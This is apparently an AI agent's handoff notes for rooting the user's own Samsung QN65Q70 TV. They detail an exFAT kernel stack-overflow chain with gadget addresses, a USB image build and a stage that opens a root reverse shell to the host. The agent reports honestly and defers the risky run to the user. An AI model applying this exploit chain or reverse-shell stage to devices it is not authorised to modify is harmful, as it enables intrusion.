# HANDOFF — Samsung QN65Q70TAFXZC (T-NKMAKUC-2743.0) rooting project

State of the work as of 2026-12-16, second session. Written for another agent
picking this up cold. Read `lab-exfat/ADDRESSES-FXZC.md` after this; it holds
the evidence for everything technical said here.

**The first session's version of this file is in git (`07a6245`). Its central
technical conclusion was wrong. §3 lists the withdrawn claims; do not rebuild
on anything from that file without checking it against §3.**

---

## 0. The one-paragraph summary

Root on this TV: **not yet. The USB image is built and verified two independent
ways, and every figure in the chain is now derived from this TV's own
bytes.** The repo's own write-up (`USB-EXPLOIT.md`) has a complete chain for
this exact kernel image, and every address in it is correct. The first
session retired that chain after "correcting" its addresses by 0x40 and
deciding its key gadget was "data, not code". Both were mistakes: a file
offset was given an address 0x40 above the real one. The image is in
`../build/nikem-usb.img` (§2.6), it passes `lab-exfat/verify_trigger.py`
(72/72) and upstream's simulator reproduces the write-up's recorded output
line for line. `ip = uniname + 1420` is confirmed from `exfat_fs.ko` (§2.5).

**Open before the run: the documented chain overruns the kernel stack.** A
1980-byte overflow ends 272 bytes past the top of the scanning thread's
8 KB kernel stack, in memory that is not the thread's own (§5.1). The
write-up's one run on an identical TV survived it. A variant that stays
inside the stack is possible but is not built (§6.1). **Nothing has been
written to the stick.**

Debloat: **measured 2026-12-16, six minutes after a reboot, none of it
survived.** No boot hook, no masks, ACR and the other telemetry services
running (§2.1). The apps that were installed are still installed.

---

## 1. Device and environment

| | |
|---|---|
| TV | Samsung **QN65Q70TAFXZC**, 10.0.0.60, platform `20_NIKEM_QTV`, Canada |
| Firmware | `T-NKMAKUC-2743.0`, Tizen 6.0, Linux 4.1.10, ARMv7 |
| Host | 10.0.0.72 (this machine); the TV's Developer Mode points at it |
| sdb | `sdb connect 10.0.0.60:26101`. Injections come in a small budget that refills with time (§9) |
| Shell | `tools/foreshell.py --tv 10.0.0.60 --callback-port 38000 '<cmd>' <secs>` as `uid 901` |
| USB stick | Lexar, ~8.0 GB, serial `AAZA479EWIPW7QPS`, label `TVROOT`, empty. **Plugged into the host now**, mounted at `/media/jchowdhary/TVROOT` (plus a 1 MB `UEFI_NTFS` partition; the image overwrites the partition table). Writing it needs `sudo`: the user is not in the `disk` group |
| Firewall | `allow from 10.0.0.60 to any port 38000 proto tcp` (confirmed by the user). The image's beacon uses this port so no new rule is needed |
| Firmware archive | `/home/jchowdhary/Downloads/T-NKMAKUC.zip` (1.69 GB) |
| Repo | A clone of `github.com/cfloinc/samsung-tv-tizen-root`, whose author's own TV (a **FXZA**) is the "reference unit". `backups/` is gitignored (it holds this TV's DUID and the signing password) |
| Upstream tooling | `../upstream-tvroot` = `gtalusan/samsung-tv-usb-root` @ `f05e957` (has `build-nikem-usb.py`, the builder stripped from this repo) |
| Build output | `../build/` (image, logs, the second stage) — outside the git repo |

No root on this TV has ever been obtained by this project. No image was
`dd`'d. The stick is untouched.

---

## 2. What is established

### 2.1 Debloat — does not persist (measured)

The first session's handoff said the TV "is debloated … all from a userland
boot hook that runs after every power-on without root". Read-only check at
**uptime 395 s** after a reboot, 2026-12-16:

```
/run/.tvroot-hook, /run/.tvroot-debloat:   No such file or directory
/opt/usr/share/tvroot:                      No such file or directory
sha256 /etc/profile.d/bash_prompt_custom.sh effe97f8ec94…   <- the VENDOR hash
masks in /run/systemd/system:               0
acr.service active   background-update.service active
contents-recognition-service.service active   vision-data-recognition-service.service active
```

There never was a boot hook on this TV; `/etc/profile.d/bash_prompt_custom.sh`
is the vendor file and the script directory does not exist. The first
session's persistence text was carried over from the reference unit's
`DEBLOAT-STATE.md` ("uptime=0.74 s uid=0 ctx=_"). What survives a reboot is
the installed apps. `background-update.service` is active: an OTA could change
the kernel and void the work in this repo.

### 2.2 TEE decryption — proven and reusable

* `tools/tee-client/` (C#, **must target `netcoreapp3.0`**; the TV has no
  .NET 8 and an 8.0 build exits silently) decrypts firmware sections through
  the TV's own TrustZone TA as `uid 5001`, no capabilities. Installed as
  `org.tvroot6.tee`.
* Output must go under `/opt/usr/home/owner/share/tmp/sdk_tools/profctl/`
  or `sdb pull` refuses it.

### 2.3 Kernel and module recovered

```
backups/artifacts/uImage-2743.bin   7,041,280 B  sha256 72b2673e1e7b…6453
backups/artifacts/exfat_core.ko        65,198 B  sha256 9905f0dd05de…3d48
backups/artifacts/exfat_fs.ko          29,566 B  sha256 ecba9abb4124…cff42   (pulled 2026-12-16)
backups/artifacts/toc.bin               3,984 B
```

`exfat_fs.ko`'s source on the TV is `/lib/modules/4.1.10/kernel/exfat_fs.ko`.

The image's banner has the same builder host, compiler and build stamp as the
`/proc/version` the first session recorded from the TV (`#1 SMP PREEMPT Thu
Jul 2 08:49:56 UTC 2026`), so it is the running kernel's build.

`exfat_fs.ko` (sha256 `ecba9abb…cff42`, 29 KB class) is **not** in
`backups/`; it is readable on the TV at `/lib/modules/4.1.10/kernel/exfat_fs.ko`.

### 2.4 The write-up's address table is correct as written

`selfcheck.py` asserts every entry of `USB-EXPLOIT.md` §4 on raw bytes at the
address as written, and four independent facts fix the address mapping
(header, pointer test, signatures, the kernel's export table). Summary:

| Symbol | VA |
|---|---|
| `ldm ip,{r2,r3,r4,r7,r8,r9,sl,sp,lr,pc}` | `0xc05455bc` |
| copy window / its epilogue | `0xc010f424` / `0xc010f200` |
| `memcpy` | `0xc020b120` |
| `call_usermodehelper` | `0xc003b87c` |
| post-copy saver / flush wrapper | `0xc04b35d0` / `0xc00128ec` |
| `v7_coherent_kern_range` | `0xc001d808` |
| cave (3240 zero bytes; code resumes at `0xc0009000`) | `0xc0008358..0xc0009000` |
| `DEST` / `SAVE_IP` / `FAKE_SP` | `0xc00083d8` / `0xc0008d00` / `0xc0008e00` |

Upstream's `nikem` profile (`upstream-tvroot/tools/build_cave_blob.py`) and
`build_kernel_stage.py` use these same addresses.

**Do not use the first session's figures** (`0xc010f464`, `0xc020b160`,
`0xc0008398`, …). They are the bytes 0x40 on from the real ones.

### 2.5 The primitive and the frame, from the module bytes

`num_ext = 67` makes the driver write 66 elements of 30 bytes over
`ffsReadDir`'s `uni_name` (`fp - 560`), each element into its own slot. A NUL
unit is stored and ends its element; a full element gets a NUL at the slot end.
Saved `r4` is at `uniname + 520` … saved `pc` at `+556`. On the path the
trigger takes, `ip = r7 + 0x310` is a live pointer into the overflow, which is
the base the `ldm ip` gadget reads its frame from. `exfat_iterate` (in
`exfat_fs.ko`) passes `de = sp + 40`, which puts `ip` at `uniname + 1420`
exactly. Detail, the success-path gate, the clobbers to design around, and
how far the overflow reaches relative to the end of the kernel stack:
`lab-exfat/ADDRESSES-FXZC.md` §3–§4.

### 2.6 The image

```
../build/nikem-usb.img   79,691,776 B (76 MiB)
sha256 03a937f4e7ac0e19ea5bab06b63ef246c34bd29adca70fcb8e21e7589db0611d
```

Built 2026-12-16 with upstream's recipe, from `upstream-tvroot/`:

```
python3 build-nikem-usb.py --profile nikem --beacon 10.0.0.72:38000 \
    --out ../build/nikem-usb.img --payload-dir ../build/p2 --force
```

* `nikem`, not `nikem-uep`: no UEP patch, nothing that outlives the boot.
* p1 (8 MiB exFAT, LBA 2048): the trigger, `num_ext` frozen at 67. Deterministic:
  two builds give a byte-identical p1 (`b6b4c6be…`).
* p2 (64 MiB, FAT32 although the builder's comments say FAT16): one file,
  `../build/p2/stage1.sh`, which only writes `/opt/usr/share/tvroot/proof.txt`.
* Kernel stage 388 bytes, cave blob 540 bytes (the write-up's was 544; the
  difference is the beacon host string's length). The frame's `r4 = 0x21c`.
* Beacon: the stage first opens a root shell to `10.0.0.72:38000` and prints
  `KERNEL-STAGE-OK`.

**The builder's own "simloop verification" step verifies nothing.** It passes
the whole disk image to the simulator, which then reads the MBR and prints
`root chain [0, 0, …]`, `num_ext=0`. The builder still exits 0. Run the
simulator on the extracted partition.

Verified two independent ways on the built file:

1. `lab-exfat/verify_trigger.py` — own parser and own replay of the driver
   loop: 72/72. Every saved register equals the value `USB-EXPLOIT.md` §5.1
   recorded; every frame address equals the kernel's bytes; the cave copy is
   replayed into the kernel's own cave and each frame read back from where the
   chain will read it; the stage's literal pool equals the export table.
2. Upstream's `simloop.py` on the extracted p1 — **identical** to the output
   the write-up recorded for the image that ran on the reference TV.

---

## 3. Withdrawn: the first session's claims

| Claim | Status |
|---|---|
| "The §4 table is uniformly offset by +0x40" (an "erratum") | **Wrong.** The table is right. The file was read at `VA - 0xc0008000` with no header adjustment |
| Cave `0xc0008398..0xc0009040` | Wrong; 0x40 high. A copy placed by it overruns live code by 64 bytes |
| "The `ldm ip` gadget does not exist"; gadget, `ip`, `DEST`, `FAKE_SP`, chain all "VOID" | **Wrong.** The gadget is at `0xc05455bc` and decodes to exactly the wanted instruction. It sits in a data table, which does not matter |
| "Kernel root … believed not reachable on this firmware with the tooling that exists" | Unfounded. Nothing was tried on hardware |
| "31,228 LDM-from-`ip` encodings … nearly all ordinary epilogues" | They are `ldm sp`. `ldm ip`: 45 |
| "Every `bl` is `0xebfffffe`"; "No symbol source exists" | 95,645 real `bl`s; the export table is in the image (8,842 records) |
| Destination "in `count_dos_name_entries`" | It is `ffsReadDir`'s `uni_name` |
| Debloat persists "without root" | Measured: nothing persists (§2.1) |
| Defects in upstream's `nikem` profile / `build_cave_blob.py` ("truncates r4/sp/pc at a zero halfword") | Not so. The one NUL unit is `copy_len`'s high half, deliberate and documented in the builder; `sp` and `pc` have none |

Why the first session's checks passed: "a frame prologue within 0x2000 bytes
before" is true almost anywhere after any function, so it cannot detect a
0x40 shift; "no prologues in the region" classifies a region as data, which
says nothing about one word; and its `selfcheck.py` read the file without the
header adjustment and encoded all of the above while printing ALL CHECKS PASS.

The lesson that replaces it: **a gadget needs its address right, the bytes
there decoding to the instruction, and the memory executable.** "Inside a real
function" is not a requirement, and a mapping mistake makes every later check
pass on the wrong bytes.

---

## 4. The chain, end to end

As `USB-EXPLOIT.md` §4.2 documents it. Status column: what has been checked,
on what.

| Step | Status |
|---|---|
| Overflow; `ffsReadDir` returns with attacker `r4`–`sl`, `fp`, `sp`, `pc` | Frame and slot offsets verified from `exfat_core.ko`; replayed on the built image |
| Success-path gate (name length and hash recomputed by the driver must match the stream entry) | Verified from the module: first 255 units, `calc_checksum_2byte`; the image passes (`ADDRESSES-FXZC.md` §4) |
| `pc = 0xc05455bc`: `ldm ip,{…}`, `ip = uniname+1420` | Gadget verified. `ip = uniname+1420` derived from this TV's `exfat_core.ko` and `exfat_fs.ko` |
| Room on the stack for a 1980-byte overflow | **Negative by 272 bytes on the `getdents` path** (`stack_margin.py`) |
| `r3 = memcpy`, `r4 = 0x21c`, `r6 = 0xc00083d8`, `fp = 0xc0008428` | Replayed from the image |
| Copy window, saver, flush wrapper, stage-0: every frame read back from the cave after a replayed `memcpy` | Verified (`verify_trigger.py`) |
| Stage: `call_usermodehelper("/bin/bash", {"bash","-c",cmd,NULL}, NULL, 0)`, then park | Disassembled; literals equal the export table. NULL `envp` is fine on this kernel: its `count()` returns 0 for NULL (`0xc0103b64`) |
| Ran on the reference FXZA "on the first attempt" | The write-up's claim. Same kernel and `exfat_core.ko`; `exfat_fs.ko` same hash per the first session's identity gate |
| Ran on **this** TV | **Never** |

---

## 5. What is not verified — the risks

1. **The documented chain overruns the kernel stack by 272 bytes.** With
   `num_ext = 67` the overflow ends at `uniname + 1980`. From the frames in
   `exfat_fs.ko` and the kernel image, the top of the scanning thread's 8 KB
   kernel stack is at `uniname + 1708` on the `getdents` path. The last 272
   bytes (the tail of the stage and 20 bytes of name pattern) land in
   whatever memory follows that stack, which is not the thread's own and
   can differ per boot. The stage's `argv` array sits beyond the top too.
   `panic_on_oops` is 0 on this TV (live value), so a crash in a thread
   kills the thread rather than rebooting; corruption of *another* task's
   data is what it does not protect against. The write-up's one run on an
   identical TV survived this. The documented boot loop (`num_ext = 70`)
   overran by 362. `lab-exfat/stack_margin.py`, `ADDRESSES-FXZC.md` §3.
2. **Nothing has run on this TV.** The overflow writes 1980 bytes on and
   past a kernel stack; the name conversion writes up to 765 more after the
   `dir_entry_t`, ending 19 bytes short of the frame.
3. **`num_ext = 70` boot-looped the reference TV.** The builder freezes 67.
   Recovery from a hang: remove the stick, power-cycle.
4. The beacon must be listening before the TV enumerates the stick, or the
   stage's `exec 9<>/dev/tcp/…` fails and nothing happens. Reboot with the
   stick still in to retry.
5. `ldm sp, {…, sp, pc}` (the "sp" field) is UNPREDICTABLE per the ARM ARM.
   It worked on the reference set.
6. The gadget sits in a data table; that is executable on the reference set's
   identical image, so on this one.
7. The success-path hash needs a charset that round-trips the name units
   (UTF-8 does). Same firmware as the reference set.

---

## 6. Next steps, in order

### 6.1 Before the run: the user's decision on the overrun

Two ways to go, both ending in the same first boot with the stick in:

**(a) The image as built.** The documented, once-validated chain, with the
272-byte overrun in §5.1.

**(b) A variant that stays inside the stack.** Feasible, not built. The
payload may be at most 108 bytes (`num_ext = 57`, 1680 bytes written, ending
28 bytes below the stack top), so the stage's command shrinks to about 26
characters and only has to evaluate a script staged beforehand:
`eval "$(cat /opt/media/x)"`. `/opt/media` and `/var/tmp` are writable by the
foothold and on persistent storage (`/tmp` is tmpfs, wiped at boot);
`/bin/sh` is bash and the kernel image holds the string `"/bin/sh"` at
`0xc058c094`. What `x` then does has no length limit. Costs: a new stage
(nobody's has ever run), `num_ext` 57 instead of the field-validated 67, one
file left on `/opt`. Gains: no write into memory that is not the thread's
own, so the worst case is an oops that kills the scanning thread.

### 6.2 The run (the user's go, and their hands)

```
IMG=/home/jchowdhary/.deepai-code/scratch/2026-12-15-target-samsung-qn65q70tafxzc-10-0-5d92738d/build/nikem-usb.img
udisksctl unmount -b /dev/sda1; udisksctl unmount -b /dev/sda2     # the stick, on the PC
sudo dd if=$IMG of=/dev/sda bs=4M conv=fsync status=progress        # destroys the stick's contents
sudo head -c 79691776 /dev/sda | sha256sum                          # must print 03a937f4…
sync; unplug the stick from the PC  # and never mount it on a PC or Mac afterwards
```

1. On the PC: `nc -lv 38000` and leave it running (nothing else on that port).
2. TV off (unplug 30 s is the reliable way). Insert the stick in the TV.
3. Power the TV on with the remote.
4. Within about a minute the listener should print `KERNEL-STAGE-OK` and a
   `bash-4.x#` prompt. `id` must say `uid=0(root)`.
5. Once p2 mounts, `stage1.sh` writes `/opt/usr/share/tvroot/proof.txt`.
6. Nothing arrives, or the TV misbehaves: unplug the TV, **remove the stick**,
   power on. Nothing persistent has been changed by the trigger.

With the stick in, the trigger fires at every boot. Remove it when done.

### 6.3 After root is confirmed

Decisions for the user, in the root shell: persistence
(`persistent-hook/apply-persistent-hook.sh` makes the boot hook real), the
UEP variant for unsigned binaries (`nikem-uep`), the debloat for real.

---

## 7. Fallback pivot (if the `ldm ip` hop fails on hardware for a reason not in §5)

`lab-exfat/pivot_scan.py`: boot-only code at `0xc00096c8`
(`mov sp, ip ; ldr ip,[sl,#0x10] ; add ip,ip,sl ; mov pc, ip`) moves `sp`
into the payload; twelve landings on a real `ldm sp, {..pc}` exist
(`ADDRESSES-FXZC.md` §6). Scanned, not built.

---

## 8. File map

```
HANDOFF.md                          this file
lab-exfat/ADDRESSES-FXZC.md         the evidence: mapping, table, cave, frame, gate, withdrawals
lab-exfat/selfcheck.py              asserts it all on raw bytes; stdlib; exits 0
lab-exfat/verify_trigger.py         verifies a built image: 72 checks; independent of the builder
lab-exfat/stack_margin.py           how far a 1980-byte overflow reaches past the kernel stack
lab-exfat/kernelimage.py            the ONLY way to touch the kernel image (mapping, encoders)
lab-exfat/mapping_test.py           mapping + §4 table; --symbol <name> looks up exports
lab-exfat/komodule.py               exfat_core.ko by symbol, relocations resolved
lab-exfat/kdis.py                   disassemble a VA range (capstone)
lab-exfat/pivot_scan.py             fallback pivot candidates (informational)
lab-exfat/simloop.py, exfatgen.py   driver-loop model, exFAT image builder
FINDINGS-FXZC.md                    live-session notes; §5.3, 5.5–5.10 corrected/added
USB-EXPLOIT.md                      the write-up. §4 is correct
DEBLOAT-STATE.md, FINDINGS.md, WRITEUP.md   the upstream author's FXZA. Not this TV
persistent-hook/                    boot hook + installer (needs a root shell)
tools/tee-client/                   TEE decrypt client (netcoreapp3.0)
tools/foreshell.py                  sdb → callback shell as uid 901
backups/artifacts/                  uImage-2743.bin, exfat_core.ko, toc.bin
../upstream-tvroot/                 builder and simulators (gtalusan @ f05e957)
../build/                           nikem-usb.img, build logs, p2/stage1.sh
```

`/tmp/venv-cs` (capstone) existed on 2026-12-16; `/tmp` is volatile.
`selfcheck.py` and `verify_trigger.py` do not need it.

---

## 9. Operational notes

* `python3 lab-exfat/selfcheck.py` must print ALL CHECKS PASS (0.3 s).
* **Quote the payload in single quotes** on the host.
* No `timeout` binary on the TV.
* **Foothold:** `sdb` stays connected and `sdb shell "0 applist"` keeps
  answering while injections are refused with `SDB injection exited 1:
  closed`. What was observed 2026-12-16: after a TV boot the first two
  injections worked and the third was refused; daemon restarts with a short
  or 45 s settle did not recover it; **after 35 minutes without any attempt
  it worked again** (three more operations over the next ~15 minutes, then
  fine again on later tries). So: it is not strictly per boot, it is a
  budget that refills with time. From the host a refusal is
  indistinguishable from a blocked callback. Space TV operations out, most
  important first.
* `foreshell.py --recover` re-injects after "closed" on the assumption that a
  closed session proves the command never ran. That is the first session's
  inference and is **not established**. Only use it with idempotent commands.

---

## 10. Housekeeping owed

* Remove the UFW rule for port 38000 when done.
* `sdb kill-server` leaves the TV connection clean.
* The user must add Twizen inside TizenBrew (`@jjg0/twizen`) — manual step.
* Nothing has been committed to the remote. The FXZC notes name this TV's
  DUID; scrub before any push to the upstream author's repository.
* The first session's `p2` payload (dropbear, keys) is not in the repo; if
  dropbear is wanted, it has to be rebuilt.
* **Two stray files on the TV**, left 2026-12-16 by a write test of this
  session: `/opt/share/.tvw` and `/opt/usr/share/.tvw` (empty, hidden). The
  foothold user can create files there but cannot unlink them. Harmless;
  `rm` them from the root shell.
